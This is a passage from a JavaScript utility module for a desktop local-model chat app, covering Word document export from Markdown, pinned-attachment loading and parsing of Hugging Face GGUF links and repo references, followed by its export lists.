  csv: "data.csv", tsv: "data.tsv", json: "data.json", jsonl: "data.jsonl", xml: "data.xml",
  yaml: "config.yaml", yml: "config.yaml", toml: "config.toml", ini: "config.ini",
  html: "page.html", htm: "page.html", css: "styles.css", svg: "image.svg",
  javascript: "script.js", js: "script.js", jsx: "script.jsx",
  typescript: "script.ts", ts: "script.ts", tsx: "script.tsx",
  python: "script.py", py: "script.py",
  bash: "script.sh", sh: "script.sh", shell: "script.sh", zsh: "script.sh",
  sql: "query.sql", r: "script.R", ruby: "script.rb", rb: "script.rb", php: "script.php",
  rust: "main.rs", rs: "main.rs", go: "main.go", swift: "main.swift", kotlin: "main.kt", kt: "main.kt",
  java: "Main.java", c: "main.c", cpp: "main.cpp", "c++": "main.cpp", csharp: "Program.cs", cs: "Program.cs",
  latex: "document.tex", tex: "document.tex", diff: "changes.diff", patch: "changes.diff",
  text: "text.txt", txt: "text.txt", plaintext: "text.txt",
};

function codeBlockFileName(lang) {
  // A fence can carry more than a language ("python title=x"): the first
  // word is the language.
  const key = String(lang == null ? "" : lang).trim().toLowerCase().split(/[\s,:;{]/)[0];
  return Object.prototype.hasOwnProperty.call(CODE_BLOCK_FILES, key) ? CODE_BLOCK_FILES[key] : "text.txt";
}

// ── Word export (chat.jsx → docx_save) ─────────────────────────────────────
//
// `docxParts(markdown, lexer)` turns a reply (or a whole chat as Markdown)
// into the three XML parts of a .docx that depend on the text: the
// document, its styles and its list numbering. Rust (src-tauri/src/docx.rs)
// adds the fixed parts and writes the file. `lexer` is `marked.lexer`, so a
// document is built from the same tokens the chat view renders.
//
// What carries over: headings, paragraphs, bold / italic / strikethrough,
// inline code and code blocks, bulleted, numbered and task lists (nested),
// quotes, tables, rules, links. Math stays as its source text, and an image
// becomes its description.

const DOCX_NS = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"';
const DOCX_HEAD = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>';
const DOCX_TABLE_BORDERS =
  "<w:tblBorders>" +
  ["top", "left", "bottom", "right", "insideH", "insideV"]
    .map((side) => `<w:${side} w:val="single" w:sz="4" w:space="0" w:color="A6A6A6"/>`)
    .join("") +
  "</w:tblBorders>";

// Text → XML text: drop what XML 1.0 cannot hold, escape the rest.
function docxEsc(s) {
  return String(s == null ? "" : s)
    .replace(/[^\x09\x0A\x0D\x20-퟿-�\u{10000}-\u{10FFFF}]/gu, "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

// marked hands inline text back already escaped for HTML; undo that.
function docxUnescape(s) {
  return String(s == null ? "" : s)
    .replace(/&#(\d+);/g, (_, n) => String.fromCodePoint(Number(n) || 0xfffd))
    .replace(/&#x([0-9a-f]+);/gi, (_, n) => String.fromCodePoint(parseInt(n, 16) || 0xfffd))
    .replace(/&lt;/g, "<")
    .replace(/&gt;/g, ">")
    .replace(/&quot;/g, '"')
    .replace(/&#39;|&apos;/g, "'")
    .replace(/&nbsp;/g, " ")
    .replace(/&amp;/g, "&");
}

// One run of text. `f` = { bold, italic, strike, code, link }.
function docxRun(text, f) {
  // A line break inside a paragraph's source is only a space.
  const t = String(text == null ? "" : text).replace(/\r?\n/g, " ");
  if (!t) return "";
  const fmt = f || {};
  let props = "";
  if (fmt.code) props += '<w:rStyle w:val="CodeChar"/>';
  else if (fmt.link) props += '<w:rStyle w:val="Hyperlink"/>';
  if (fmt.bold) props += "<w:b/>";
  if (fmt.italic) props += "<w:i/>";
  if (fmt.strike) props += "<w:strike/>";
  return `<w:r>${props ? `<w:rPr>${props}</w:rPr>` : ""}<w:t xml:space="preserve">${docxEsc(t)}</w:t></w:r>`;
}

// Inline tokens → runs.
function docxInline(tokens, f) {
  const fmt = f || {};
  let out = "";
  for (const t of tokens || []) {
    if (!t) continue;
    switch (t.type) {
      case "strong":
        out += docxInline(t.tokens, { ...fmt, bold: true });
        break;
      case "em":
        out += docxInline(t.tokens, { ...fmt, italic: true });
        break;
      case "del":
        out += docxInline(t.tokens, { ...fmt, strike: true });
        break;
      case "codespan":
        out += docxRun(docxUnescape(t.text), { ...fmt, code: true });
        break;
      case "br":
        out += "<w:r><w:br/></w:r>";
        break;
      case "link": {
        const href = String(t.href || "");
        const inner = docxInline(t.tokens && t.tokens.length ? t.tokens : [{ type: "text", text: t.text || href }], {
          ...fmt,
          link: /^(https?:|mailto:)/i.test(href),
        });
        // A field needs no entry in the package's relationships.
        out += /^(https?:|mailto:)/i.test(href)
          ? `<w:fldSimple w:instr="${docxEsc(` HYPERLINK "${href.replace(/"/g, "%22").replace(/\\/g, "%5C")}" `)}">${inner}</w:fldSimple>`
          : inner;
        break;
      }
      case "image":
        out += docxRun(t.text || t.title || t.href || "", fmt);
        break;
      case "html": {
        const raw = String(t.raw || t.text || "");
        if (/^<br\s*\/?>$/i.test(raw.trim())) out += "<w:r><w:br/></w:r>";
        else out += docxRun(docxUnescape(raw.replace(/<[^>]*>/g, "")), fmt);
        break;
      }
      case "text":
      case "escape":
      default:
        if (t.tokens && t.tokens.length) out += docxInline(t.tokens, fmt);
        else out += docxRun(docxUnescape(t.text != null ? t.text : t.raw), fmt);
    }
  }
  return out;
}

// One paragraph. `p` = { style, num: { id, level }, indent, align, rule }.
function docxPara(runs, p) {
  const o = p || {};
  let props = "";
  if (o.style) props += `<w:pStyle w:val="${o.style}"/>`;
  if (o.num) props += `<w:numPr><w:ilvl w:val="${o.num.level}"/><w:numId w:val="${o.num.id}"/></w:numPr>`;
  if (o.rule) props += '<w:pBdr><w:bottom w:val="single" w:sz="6" w:space="1" w:color="A6A6A6"/></w:pBdr>';
  if (o.indent) props += `<w:ind w:left="${o.indent}"/>`;
  if (o.align === "center" || o.align === "right") props += `<w:jc w:val="${o.align}"/>`;
  return `<w:p>${props ? `<w:pPr>${props}</w:pPr>` : ""}${runs || ""}</w:p>`;
}

// Block tokens → paragraphs and tables. `ctx` = { quote, list: { id, level },
// first } — `first` marks the paragraph that carries an item's bullet or
// number; `state.lists` collects the numbered lists for the numbering part.
function docxBlocks(tokens, ctx, state) {
  const c = ctx || {};
  let out = "";
  let first = !!c.first;
  // The paragraph settings for where we are: in a list item, in a quote.
  const here = (extra) => {
    const p = { ...(extra || {}) };
    if (c.list) {
      if (!p.style) p.style = "ListParagraph";
      if (first) p.num = { id: c.list.id, level: c.list.level };
      else p.indent = 720 * (c.list.level + 1);
      first = false;
    } else if (c.quote && !p.style) {
      p.style = "Quote";
    }
    return p;
  };
  for (const t of tokens || []) {
    if (!t) continue;
    switch (t.type) {
      case "space":
        break;
      case "heading":
        out += docxPara(docxInline(t.tokens), here({ style: `Heading${Math.min(Math.max(t.depth || 1, 1), 4)}` }));
        break;
      case "paragraph":
      case "text": {
        let runs = docxInline(t.tokens && t.tokens.length ? t.tokens : [{ type: "text", text: t.text }]);
        if (c.task != null && first) runs = docxRun(c.task ? "☑ " : "☐ ") + runs;
        out += docxPara(runs, here());
        break;
      }
      case "code": {
        const lines = String(t.text || "").replace(/\r\n?/g, "\n").split("\n");
        const indent = c.list ? 720 * (c.list.level + 1) : 0;
        first = false;
        for (const line of lines) {
          // Tabs would jump to Word's tab stops; four spaces keep the shape.
          out += docxPara(docxRun(line.replace(/\t/g, "    ") || " "), { style: "Code", indent });
        }
        break;
      }
      case "blockquote":
        out += docxBlocks(t.tokens, { ...c, quote: true, first: false }, state);
        first = false;
        break;
      case "list": {
        const level = c.list ? Math.min(c.list.level + 1, 8) : 0;
        let id = 1; // every bulleted list shares the one bullet definition
        if (t.ordered) {
          // A numbered list gets its own entry, so it starts at its own number.
          id = 2 + state.lists.length;
          state.lists.push({ id, level, start: Number(t.start) > 0 ? Number(t.start) : 1 });
        }
        for (const item of t.items || []) {
          out += docxBlocks(item.tokens, { quote: c.quote, list: { id, level }, first: true, task: item.task ? !!item.checked : null }, state);
        }
        first = false;
        break;
      }
      case "table": {
        const cell = (cellTok, i, header) =>
          `<w:tc><w:tcPr><w:tcW w:w="0" w:type="auto"/></w:tcPr>${docxPara(
            docxInline(cellTok && cellTok.tokens, header ? { bold: true } : null),
            { style: "TableText", align: (t.align || [])[i] },
          )}</w:tc>`;
        const row = (cells, header) =>
          `<w:tr>${header ? "<w:trPr><w:tblHeader/></w:trPr>" : ""}${(cells || []).map((x, i) => cell(x, i, header)).join("")}</w:tr>`;
        const cols = Math.max((t.header || []).length, 1);
        out +=
          // Borders are stated on the table as well as in its style: not
          // every reader applies a table style.
          `<w:tbl><w:tblPr><w:tblStyle w:val="TableGrid"/><w:tblW w:w="0" w:type="auto"/>${DOCX_TABLE_BORDERS}</w:tblPr>` +
          `<w:tblGrid>${`<w:gridCol w:w="${Math.floor(9000 / cols)}"/>`.repeat(cols)}</w:tblGrid>` +
          row(t.header, true) +
          (t.rows || []).map((r) => row(r, false)).join("") +
          "</w:tbl>" +
          // Word needs a paragraph between a table and whatever follows.
          docxPara("", { style: "TableText" });
        first = false;
        break;
      }
      case "hr":
        out += docxPara("", { rule: true });
        first = false;
        break;
      case "html": {
        const text = docxUnescape(String(t.raw || t.text || "").replace(/<[^>]*>/g, "")).trim();
        if (text) out += docxPara(docxRun(text), here());
        break;
      }
      default:
        if (t.tokens && t.tokens.length) out += docxPara(docxInline(t.tokens), here());
        else if (String(t.raw || "").trim()) out += docxPara(docxRun(t.raw), here());
    }
  }
  return out;
}

// The styles the document part names. Arial and Courier New are on every
// Mac and every Windows PC, with or without Word, so no reader reports a
// missing font.
function docxStylesXml() {
  const font = (name) => `<w:rFonts w:ascii="${name}" w:hAnsi="${name}" w:cs="${name}" w:eastAsia="${name}"/>`;
  const heading = (n, size, extra) =>
    `<w:style w:type="paragraph" w:styleId="Heading${n}"><w:name w:val="heading ${n}"/><w:basedOn w:val="Normal"/><w:next w:val="Normal"/><w:qFormat/>` +
    `<w:pPr><w:keepNext/><w:spacing w:before="${n === 1 ? 320 : 240}" w:after="80"/><w:outlineLvl w:val="${n - 1}"/></w:pPr>` +
    `<w:rPr><w:b/>${extra || ""}<w:sz w:val="${size}"/><w:szCs w:val="${size}"/></w:rPr></w:style>`;
  return (
    `${DOCX_HEAD}<w:styles ${DOCX_NS}>` +
    `<w:docDefaults><w:rPrDefault><w:rPr>${font("Arial")}<w:sz w:val="22"/><w:szCs w:val="22"/></w:rPr></w:rPrDefault>` +
    '<w:pPrDefault><w:pPr><w:spacing w:after="160" w:line="264" w:lineRule="auto"/></w:pPr></w:pPrDefault></w:docDefaults>' +
    // The font is on Normal as well as in the defaults: Pages and Quick Look
    // read it only from the style.
    `<w:style w:type="paragraph" w:default="1" w:styleId="Normal"><w:name w:val="Normal"/><w:qFormat/><w:rPr>${font("Arial")}<w:sz w:val="22"/><w:szCs w:val="22"/></w:rPr></w:style>` +
    '<w:style w:type="character" w:default="1" w:styleId="DefaultParagraphFont"><w:name w:val="Default Paragraph Font"/><w:uiPriority w:val="1"/><w:semiHidden/></w:style>' +
    heading(1, 32) +
    heading(2, 26) +
    heading(3, 24) +
    heading(4, 22, "<w:i/>") +
    '<w:style w:type="paragraph" w:styleId="ListParagraph"><w:name w:val="List Paragraph"/><w:basedOn w:val="Normal"/><w:qFormat/>' +
    '<w:pPr><w:spacing w:after="60"/></w:pPr></w:style>' +
    '<w:style w:type="paragraph" w:styleId="Quote"><w:name w:val="Quote"/><w:basedOn w:val="Normal"/><w:qFormat/>' +
    '<w:pPr><w:pBdr><w:left w:val="single" w:sz="12" w:space="8" w:color="BFBFBF"/></w:pBdr><w:ind w:left="360"/></w:pPr>' +
    '<w:rPr><w:color w:val="595959"/></w:rPr></w:style>' +
    '<w:style w:type="paragraph" w:styleId="Code"><w:name w:val="Code"/><w:basedOn w:val="Normal"/><w:qFormat/>' +
    '<w:pPr><w:shd w:val="clear" w:color="auto" w:fill="F2F2F2"/><w:spacing w:after="0" w:line="240" w:lineRule="auto"/></w:pPr>' +
    `<w:rPr>${font("Courier New")}<w:sz w:val="18"/><w:szCs w:val="18"/></w:rPr></w:style>` +
    '<w:style w:type="character" w:styleId="CodeChar"><w:name w:val="Code Char"/>' +
    `<w:rPr>${font("Courier New")}<w:sz w:val="19"/><w:szCs w:val="19"/></w:rPr></w:style>` +
    '<w:style w:type="character" w:styleId="Hyperlink"><w:name w:val="Hyperlink"/><w:rPr><w:color w:val="0563C1"/><w:u w:val="single"/></w:rPr></w:style>' +
    '<w:style w:type="paragraph" w:styleId="TableText"><w:name w:val="Table Text"/><w:basedOn w:val="Normal"/>' +
    '<w:pPr><w:spacing w:after="0"/></w:pPr></w:style>' +
    '<w:style w:type="table" w:default="1" w:styleId="TableNormal"><w:name w:val="Normal Table"/><w:uiPriority w:val="99"/><w:semiHidden/>' +
    '<w:tblPr><w:tblInd w:w="0" w:type="dxa"/><w:tblCellMar><w:top w:w="0" w:type="dxa"/><w:left w:w="108" w:type="dxa"/><w:bottom w:w="0" w:type="dxa"/><w:right w:w="108" w:type="dxa"/></w:tblCellMar></w:tblPr></w:style>' +
    '<w:style w:type="table" w:styleId="TableGrid"><w:name w:val="Table Grid"/><w:basedOn w:val="TableNormal"/>' +
    `<w:tblPr>${DOCX_TABLE_BORDERS}<w:tblCellMar><w:top w:w="60" w:type="dxa"/><w:left w:w="108" w:type="dxa"/><w:bottom w:w="60" w:type="dxa"/><w:right w:w="108" w:type="dxa"/></w:tblCellMar></w:tblPr></w:style>` +
    "</w:styles>"
  );
}

// The list definitions: one for bullets (list 1), then one per numbered
// list in the document, so each starts at its own number. (A shared
// definition with a per-list "start again" is read by Word but not by
// Pages or Quick Look, which carried the count on from the list before.)
function docxNumberingXml(lists) {
  const bullets = ["\u2022", "\u25E6", "\u25AA"];
  const formats = ["decimal", "lowerLetter", "lowerRoman"];
  // `list` = null for bullets, else { level, start }.
  const levels = (list) => {
    let out = "";
    for (let i = 0; i < 9; i++) {
      out +=
        `<w:lvl w:ilvl="${i}"><w:start w:val="${list && list.level === i ? list.start : 1}"/>` +
        (list
          ? `<w:numFmt w:val="${formats[i % 3]}"/><w:lvlText w:val="%${i + 1}."/>`
          : `<w:numFmt w:val="bullet"/><w:lvlText w:val="${bullets[i % 3]}"/>`) +
        `<w:lvlJc w:val="left"/><w:pPr><w:ind w:left="${720 * (i + 1)}" w:hanging="360"/></w:pPr></w:lvl>`;
    }
    return out;
  };
  const all = lists || [];
  return (
    `${DOCX_HEAD}<w:numbering ${DOCX_NS}>` +
    `<w:abstractNum w:abstractNumId="1"><w:multiLevelType w:val="hybridMultilevel"/>${levels(null)}</w:abstractNum>` +
    all
      .map((l) => `<w:abstractNum w:abstractNumId="${l.id}"><w:multiLevelType w:val="hybridMultilevel"/>${levels(l)}</w:abstractNum>`)
      .join("") +
    '<w:num w:numId="1"><w:abstractNumId w:val="1"/></w:num>' +
    all.map((l) => `<w:num w:numId="${l.id}"><w:abstractNumId w:val="${l.id}"/></w:num>`).join("") +
    "</w:numbering>"
  );
}

// US Letter where it is the paper in use, A4 everywhere else.
function docxUsesLetter(locale) {
  const m = /[-_]([A-Za-z]{2})\b/.exec(String(locale || ""));
  return !!m && ["US", "CA", "MX", "PH"].includes(m[1].toUpperCase());
}

//   markdown   the text to save
//   lexer      marked.lexer
//   opts       { letter } — US Letter instead of A4
// → { document, styles, numbering }, each a complete XML file.
function docxParts(markdown, lexer, opts) {
  const o = opts || {};
  const state = { lists: [] };
  // Math is lifted out first, as the chat view does: left in, `$a_i$ and
  // $b_i$` would lose its underscores to emphasis. It goes back as its
  // source text.
  const { text: source, segments } = extractMathSegments(String(markdown || ""));
  let tokens = [];
  try {
    tokens = lexer(source) || [];
  } catch (_) {
    // Text marked cannot read still saves, as plain paragraphs.
    tokens = source
      .split(/\n{2,}/)
      .map((text) => ({ type: "paragraph", text, tokens: [{ type: "text", text: docxEsc(text) }] }));
  }
  const body = (docxBlocks(tokens, null, state) || docxPara("")).replace(/ekmath(\d+)htamke/g, (m, k) =>
    segments[k] ? docxEsc(segments[k].tex) : m,
  );
  const page = o.letter ? '<w:pgSz w:w="12240" w:h="15840"/>' : '<w:pgSz w:w="11906" w:h="16838"/>';
  return {
    document:
      `${DOCX_HEAD}<w:document ${DOCX_NS}><w:body>${body}` +
      `<w:sectPr>${page}<w:pgMar w:top="1440" w:right="1440" w:bottom="1440" w:left="1440" w:header="720" w:footer="720" w:gutter="0"/></w:sectPr>` +
      "</w:body></w:document>",
    styles: docxStylesXml(),
    numbering: docxNumberingXml(state.lists),
  };
}

if (typeof window !== "undefined") {
  window.detectPlatform = detectPlatform;
  window.IS_MAC = IS_MAC;
  window.IS_LINUX = IS_LINUX;
  window.IS_WIN = IS_WIN;
  window.MOD_GLYPH = MOD_GLYPH;
  window.ENTER_GLYPH = ENTER_GLYPH;
  window.HOTKEY_MOD_CODES = HOTKEY_MOD_CODES;
  window.formatHotkey = formatHotkey;
  window.hotkeyFromEvent = hotkeyFromEvent;
  window.escapeHtml = escapeHtml;
  window.escapeAttr = escapeAttr;
  window.relativeTime = relativeTime;
  window.tryParseJson = tryParseJson;
  window.genId = genId;
  window.formatBytes = formatBytes;
  window.accumulatePullProgress = accumulatePullProgress;
  window.voiceModelProgress = voiceModelProgress;
  window.formatClock = formatClock;
  window.applyThinkPref = applyThinkPref;
  window.reasoningInit = reasoningInit;
  window.reasoningAdd = reasoningAdd;
  window.reasoningClose = reasoningClose;
  window.reasoningFields = reasoningFields;
  window.thoughtLabel = thoughtLabel;
  window.ctxSizeLabel = ctxSizeLabel;
  window.recommendGemmaModel = recommendGemmaModel;
  window.recommendEngineModel = recommendEngineModel;
  window.planClosePrivateTabs = planClosePrivateTabs;
  window.chatIdOfMessage = chatIdOfMessage;
  window.recipeToFormDefaults = recipeToFormDefaults;
  window.buildTodayDigest = buildTodayDigest;
  window.bucketChatsByDate = bucketChatsByDate;
  window.getTauriRoot = getTauriRoot;
  window.getInvoke = getInvoke;
  window.getChannel = getChannel;
  window.getDialogApi = getDialogApi;
  window.getShellApi = getShellApi;
  window.getEventApi = getEventApi;
  window.getNotificationApi = getNotificationApi;
  window.getWindowApi = getWindowApi;
  window.instantiateSpacePinnedAttachments = instantiateSpacePinnedAttachments;
  window.hexToRgbTriplet = hexToRgbTriplet;
  window.lightenHex = lightenHex;
  window.isLocalEndpoint = isLocalEndpoint;
  window.previewSnippet = previewSnippet;
  window.SELECTION_ACTIONS = SELECTION_ACTIONS;
  window.buildSelectionRequest = buildSelectionRequest;
  window.CONTEXT_REPLY_RESERVE = CONTEXT_REPLY_RESERVE;
  window.requestTextChars = requestTextChars;
  window.needsContextCheck = needsContextCheck;
  window.contextOverflowText = contextOverflowText;
  window.contextPreflight = contextPreflight;
  window.describeContextOverflow = describeContextOverflow;
  window.extractMathSegments = extractMathSegments;
  window.codeBlockFileName = codeBlockFileName;
  window.docxParts = docxParts;
  window.docxUsesLetter = docxUsesLetter;
  window.restoreMathSegments = restoreMathSegments;
  window.replyImageIsInline = replyImageIsInline;
  window.MODEL_TIER_INFO = MODEL_TIER_INFO;
  window.MODEL_TIER_ORDER = MODEL_TIER_ORDER;
  window.modelTiers = modelTiers;
  window.describeModel = describeModel;
  window.chatDocumentCount = chatDocumentCount;
  window.documentsLabel = documentsLabel;
  window.netPurposeWords = netPurposeWords;
  window.netResultWords = netResultWords;
  window.netBytesWords = netBytesWords;
  window.netRowTitle = netRowTitle;
  window.netWhen = netWhen;
  window.netSentOffWords = netSentOffWords;
  window.netCountsWords = netCountsWords;
  window.LOOK_DEFAULT = LOOK_DEFAULT;
  window.LOOK_CHOICES = LOOK_CHOICES;
  window.normalizeLook = normalizeLook;
  window.resolveLook = resolveLook;
  window.TEMPLATE_STAR = TEMPLATE_STAR;
  window.isStarred = isStarred;
  window.sortTemplates = sortTemplates;
  window.starredTemplates = starredTemplates;
  window.filterTemplates = filterTemplates;
  window.templateHint = templateHint;
  window.templateCopyName = templateCopyName;
  window.chatsInWorkspace = chatsInWorkspace;
  window.workspaceSummaries = workspaceSummaries;
  window.recentChatItems = recentChatItems;
  window.tabWorkspaceId = tabWorkspaceId;
  window.unsavedTabsForWorkspace = unsavedTabsForWorkspace;
  window.nextTabInWorkspace = nextTabInWorkspace;
  window.privacyStatus = privacyStatus;
  window.workspaceDocsLabel = workspaceDocsLabel;
  window.externalLinkTarget = externalLinkTarget;
}

// ── instantiateSpacePinnedAttachments ────────────────────────────────────
//
// Instantiate a Space's pinned files/folders as real chat attachments on a
// freshly-minted chat. Reuses the existing Rust commands —
// `attachment_add_files` (batches every file path in one call) and
// `attachment_add_folder` (one walker task per folder).
//
// Pure dispatcher: takes `invokeFn` as a parameter rather than reading a
// global so the node:test runner can stand it up against an in-memory
// recording mock without booting the WebView. Errors are surfaced via the
// optional `onError(e, kind, path?)` callback; the App layer turns those
// into toasts. `onComplete()` fires after every dispatch resolves — the
// App uses it to refresh `chatAttachments`.
//
// Contract pinned by ui/__tests__/utils.test.js:
//   • Files are batched into ONE attachment_add_files call regardless of
//     count — a Space with 12 pinned files doesn't make 12 round-trips.
//   • Folders are dispatched serially (one attachment_add_folder per
//     folder) so the Rust walker doesn't contend on the SQLite write
//     lock; running 3 walkers in parallel would just queue inside
//     rusqlite anyway.
//   • A per-folder failure does NOT block subsequent folders — useful
//     for partially-broken Space states (one pinned folder was moved
//     off disk; the rest should still load).
//   • Files dispatch BEFORE folders so the user sees small inline
//     attachments while the walker churns.
//   • Empty / non-array `pinned` → fast-return, no invokes, but
//     onComplete still fires so callers can do unconditional cleanup.
async function instantiateSpacePinnedAttachments(invokeFn, chatId, pinned, opts) {
  opts = opts || {};
  if (!chatId || !Array.isArray(pinned) || pinned.length === 0) {
    if (opts.onComplete) opts.onComplete();
    return;
  }
  const filePaths = pinned
    .filter(function (a) { return a && a.kind === "file"; })
    .map(function (a) { return a.path; })
    .filter(Boolean);
  const folderPaths = pinned
    .filter(function (a) { return a && a.kind === "folder"; })
    .map(function (a) { return a.path; })
    .filter(Boolean);

  if (filePaths.length) {
    try {
      await invokeFn("attachment_add_files", { chatId: chatId, paths: filePaths });
    } catch (e) {
      if (opts.onError) opts.onError(e, "files");
    }
  }

  for (const path of folderPaths) {
    try {
      await invokeFn("attachment_add_folder", { chatId: chatId, path: path });
    } catch (e) {
      if (opts.onError) opts.onError(e, "folder", path);
    }
  }

  if (opts.onComplete) opts.onComplete();
}

// Derive a valid local model name from a .gguf file name: drop the
// extension, lowercase, fold anything outside [a-z0-9._-] to a single dash,
// and trim stray separators. Guaranteed slash-free and either non-empty or
// null, so the result always satisfies engine::validate_model_name (which
// rejects '/', '\\', '\0', a leading '.', and the empty string).
function ggufNameFromFile(file) {
  const base = String(file || "").replace(/\.gguf$/i, "");
  const name = base
    .toLowerCase()
    .replace(/[^a-z0-9._-]+/g, "-")
    .replace(/-{2,}/g, "-")
    .replace(/^[-.]+/, "")
    .replace(/[-.]+$/g, "");
  return name || null;
}

// Parse a user-pasted Hugging Face link (or scheme-less host path) that
// points at a single .gguf file, and derive a safe local model name from the
// file name. Returns { url, name, file } or null when the input isn't a
// usable .gguf link. This is the "add from a link" path — the user pastes
// one thing and we figure out the download URL and a name for it.
//
// Accepts:
//   https://huggingface.co/org/repo/resolve/main/model.gguf   (as-is)
//   https://huggingface.co/org/repo/blob/main/model.gguf      (blob → resolve)
//   huggingface.co/org/repo/resolve/main/model.gguf           (adds https://)
// engine_download_custom requires https:// and a slash-free name, so we
// reject non-https and non-.gguf up front and always hand back a safe name.
function parseHfGgufLink(raw) {
  let s = (raw || "").trim().replace(/^["'<]+/, "").replace(/["'>]+$/, "");
  if (!s) return null;
  // Bare "host.tld/…" with no scheme → assume https (people paste the
  // address-bar text without the protocol).
  if (!/^https?:\/\//i.test(s) && /^[\w-]+(\.[\w-]+)+\//.test(s)) {
    s = "https://" + s;
  }
  let url;
  try {
    url = new URL(s);
  } catch {
    return null;
  }
  if (url.protocol !== "https:") return null;
  if (!/\.gguf$/i.test(url.pathname)) return null;
  // On Hugging Face the shareable page URL is /blob/; the downloadable one is
  // /resolve/. Rewrite so a pasted page link just works.
  if (/(^|\.)huggingface\.co$/i.test(url.hostname)) {
    url.pathname = url.pathname.replace("/blob/", "/resolve/");
  }
  let file = "";
  try {
    file = decodeURIComponent(url.pathname.split("/").pop() || "");
  } catch {
    file = url.pathname.split("/").pop() || "";
  }
  const name = ggufNameFromFile(file);
  if (!name) return null;
  return { url: url.toString(), name, file };
}

// Reduce a pasted repo ref to a canonical `org/model`, or null. Accepts a bare
// `org/model` or a huggingface.co URL (any /tree, /blob, … suffix); rejects
// other hosts and anything ending in .gguf (that's a direct file → the caller
// uses parseHfGgufLink instead). Mirrors engine::downloads::normalize_repo.
function parseHfRepo(raw) {
  let s = (raw || "").trim().replace(/^["'<]+/, "").replace(/["'>]+$/, "").trim();
  if (!s) return null;
  if (/\.gguf$/i.test(s.split(/[?#]/)[0])) return null; // a direct file, not a repo
  let path = s;
  if (/^https?:\/\//i.test(s)) {
    let url;
    try {
      url = new URL(s);
    } catch {
      return null;
    }
    if (!/(^|\.)huggingface\.co$/i.test(url.hostname)) return null;
    path = url.pathname.replace(/^\/+/, "");
  } else if (/^huggingface\.co\//i.test(s)) {
    path = s.replace(/^huggingface\.co\//i, "");
  }
  const segs = path.split("/").filter(Boolean);
  if (segs.length < 2) return null;
  const [org, repo] = segs;
  const ok = (x) => /^[\w.-]+$/.test(x);
  if (!ok(org) || !ok(repo)) return null;
  return `${org}/${repo}`;
}

// Pull a quantization tag (Q4_K_M, Q8_0, IQ4_XS, F16, …) out of a .gguf file
// name for display, or "" when none is present. Purely cosmetic.
function ggufQuantLabel(path) {
  const f = String(path || "").split("/").pop() || "";
  const m = f.match(/(IQ\d+[A-Z0-9_]*|Q\d+(?:_[A-Z0-9]+)*|BF16|F16|F32)/i);
  return m ? m[1].toUpperCase() : "";
}

if (typeof module !== "undefined" && module.exports) {
  module.exports = {
    detectPlatform,
    IS_MAC,
    IS_LINUX,
    IS_WIN,
    MOD_GLYPH,
    ENTER_GLYPH,
    HOTKEY_MOD_CODES,
    formatHotkey,
    hotkeyFromEvent,
    escapeHtml,
    escapeAttr,
    relativeTime,
    tryParseJson,
    genId,
    formatBytes,
    accumulatePullProgress,
    voiceModelProgress,
    formatClock,
    applyThinkPref,
    reasoningInit,
    reasoningAdd,
    reasoningClose,
    reasoningFields,
    thoughtLabel,
    ctxSizeLabel,
    recommendGemmaModel,
    recommendEngineModel,
    planClosePrivateTabs,
    chatIdOfMessage,
    ggufNameFromFile,
    parseHfGgufLink,
    parseHfRepo,
    ggufQuantLabel,
    recipeToFormDefaults,
    buildTodayDigest,
    bucketChatsByDate,
    getTauriRoot,
    getInvoke,
    getChannel,
    getDialogApi,
    getShellApi,
    getEventApi,
    getNotificationApi,
    getWindowApi,
    instantiateSpacePinnedAttachments,
    hexToRgbTriplet,
    lightenHex,
    isLocalEndpoint,
    previewSnippet,
    SELECTION_ACTIONS,
    buildSelectionRequest,
    CONTEXT_REPLY_RESERVE,
    requestTextChars,
    needsContextCheck,
    contextOverflowText,
    contextPreflight,
    describeContextOverflow,
    extractMathSegments,
    codeBlockFileName,
    docxParts,
    docxUsesLetter,
    docxNumberingXml,
    restoreMathSegments,
    replyImageIsInline,
    externalLinkTarget,
    MODEL_TIER_INFO,
    MODEL_TIER_ORDER,
    modelTiers,
    describeModel,
    chatDocumentCount,
    documentsLabel,
    netPurposeWords,
    netResultWords,
    netBytesWords,
    netRowTitle,
    netWhen,
    netSentOffWords,
    netCountsWords,
    LOOK_DEFAULT,
    LOOK_CHOICES,
    normalizeLook,
    resolveLook,
    TEMPLATE_STAR,
    isStarred,
    sortTemplates,
    starredTemplates,
    filterTemplates,
    templateHint,
    templateCopyName,
    chatsInWorkspace,
    workspaceSummaries,
    recentChatItems,
    tabWorkspaceId,
    unsavedTabsForWorkspace,
    nextTabInWorkspace,
    privacyStatus,
    workspaceDocsLabel,
  };
}
